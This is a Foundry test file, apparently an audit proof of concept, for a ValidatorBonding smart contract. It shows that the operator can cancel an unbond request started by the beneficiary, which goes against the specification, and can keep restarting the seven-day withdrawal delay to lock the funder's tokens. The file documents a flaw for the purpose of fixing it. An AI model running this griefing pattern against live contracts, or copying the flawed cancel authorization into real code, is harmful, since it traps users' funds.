// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.30;

import { Test } from "forge-std/Test.sol";

import { ValidatorBonding } from "../../src/ValidatorBonding.sol";
import { IValidatorBonding } from "../../src/interfaces/IValidatorBonding.sol";
import { MockERC20 } from "../mocks/MockERC20.sol";

contract ValidatorBondingCancelGriefPoC is Test {
    MockERC20 internal sup;
    ValidatorBonding internal bonding;

    address internal admin;
    address internal governor;
    address internal operator;
    address internal foundation;
    address internal delegateKey;

    uint256 internal constant MINIMUM_BOND = 1_000_000 ether;
    uint256 internal constant UNBONDING_PERIOD = 7 days;

    function setUp() public {
        admin = makeAddr("admin");
        governor = makeAddr("governor");
        operator = makeAddr("operator");
        foundation = makeAddr("foundation");
        delegateKey = makeAddr("delegateKey");

        sup = new MockERC20("Staked UP", "sUP", 18);
        bonding = new ValidatorBonding(
            address(sup), MINIMUM_BOND, UNBONDING_PERIOD, admin, governor
        );

        sup.mint(foundation, MINIMUM_BOND);

        // The operator pre-approves the Foundation to fund the bond while retaining
        // operator identity. The Foundation is the immutable beneficiary.
        vm.prank(operator);
        bonding.approveBondFor(foundation, foundation, delegateKey);

        vm.startPrank(foundation);
        sup.approve(address(bonding), type(uint256).max);
        bonding.bondFor(operator, MINIMUM_BOND);
        vm.stopPrank();

        IValidatorBonding.BondRecord memory record = bonding.getBond(operator);
        assertEq(record.beneficiary, foundation);
        assertEq(record.amount, MINIMUM_BOND);
        assertEq(uint256(record.status), uint256(IValidatorBonding.ValidatorStatus.Bonded));
    }

    function test_Control_InitiatorCanCancelOwnUnbond() public {
        vm.prank(foundation);
        bonding.requestUnbond(operator, MINIMUM_BOND);

        IValidatorBonding.BondRecord memory requested = bonding.getBond(operator);
        assertEq(requested.unbondingInitiator, foundation);

        vm.prank(foundation);
        bonding.cancelUnbond(operator);

        IValidatorBonding.BondRecord memory cancelled = bonding.getBond(operator);
        assertEq(cancelled.unbondingAmount, 0);
        assertEq(cancelled.unbondingInitiator, address(0));
        assertEq(uint256(cancelled.status), uint256(IValidatorBonding.ValidatorStatus.Bonded));
    }

    function test_PoC_OperatorCanCancelBeneficiaryInitiatedUnbond() public {
        vm.prank(foundation);
        bonding.requestUnbond(operator, MINIMUM_BOND);

        IValidatorBonding.BondRecord memory requested = bonding.getBond(operator);
        assertEq(requested.unbondingInitiator, foundation);
        assertEq(requested.unbondingAmount, MINIMUM_BOND);

        // Specification requires only the initiator to be able to cancel, but the
        // implementation authorizes either operator or beneficiary.
        vm.prank(operator);
        bonding.cancelUnbond(operator);

        IValidatorBonding.BondRecord memory cancelled = bonding.getBond(operator);
        assertEq(cancelled.unbondingAmount, 0);
        assertEq(cancelled.unbondingDeadline, 0);
        assertEq(cancelled.unbondingInitiator, address(0));
        assertEq(uint256(cancelled.status), uint256(IValidatorBonding.ValidatorStatus.Bonded));
        assertEq(sup.balanceOf(foundation), 0);
        assertEq(sup.balanceOf(address(bonding)), MINIMUM_BOND);
    }

    function test_PoC_OperatorCanRepeatedlyRestartBeneficiaryWithdrawalDelay() public {
        for (uint256 i; i < 3; ++i) {
            vm.prank(foundation);
            bonding.requestUnbond(operator, MINIMUM_BOND);

            IValidatorBonding.BondRecord memory requested = bonding.getBond(operator);
            assertEq(requested.unbondingInitiator, foundation);

            // The operator cancels immediately, forcing the beneficiary to begin a fresh
            // seven-day unbonding period each time.
            vm.prank(operator);
            bonding.cancelUnbond(operator);

            vm.warp(block.timestamp + UNBONDING_PERIOD);
        }

        assertEq(sup.balanceOf(foundation), 0);
        assertEq(sup.balanceOf(address(bonding)), MINIMUM_BOND);

        IValidatorBonding.BondRecord memory record = bonding.getBond(operator);
        assertEq(record.unbondingAmount, 0);
        assertEq(uint256(record.status), uint256(IValidatorBonding.ValidatorStatus.Bonded));
    }

    function test_PoC_BeneficiaryCanAlsoCancelOperatorInitiatedUnbond() public {
        vm.prank(operator);
        bonding.requestUnbond(operator, MINIMUM_BOND);

        IValidatorBonding.BondRecord memory requested = bonding.getBond(operator);
        assertEq(requested.unbondingInitiator, operator);

        vm.prank(foundation);
        bonding.cancelUnbond(operator);

        IValidatorBonding.BondRecord memory cancelled = bonding.getBond(operator);
        assertEq(cancelled.unbondingAmount, 0);
        assertEq(uint256(cancelled.status), uint256(IValidatorBonding.ValidatorStatus.Bonded));
    }
}
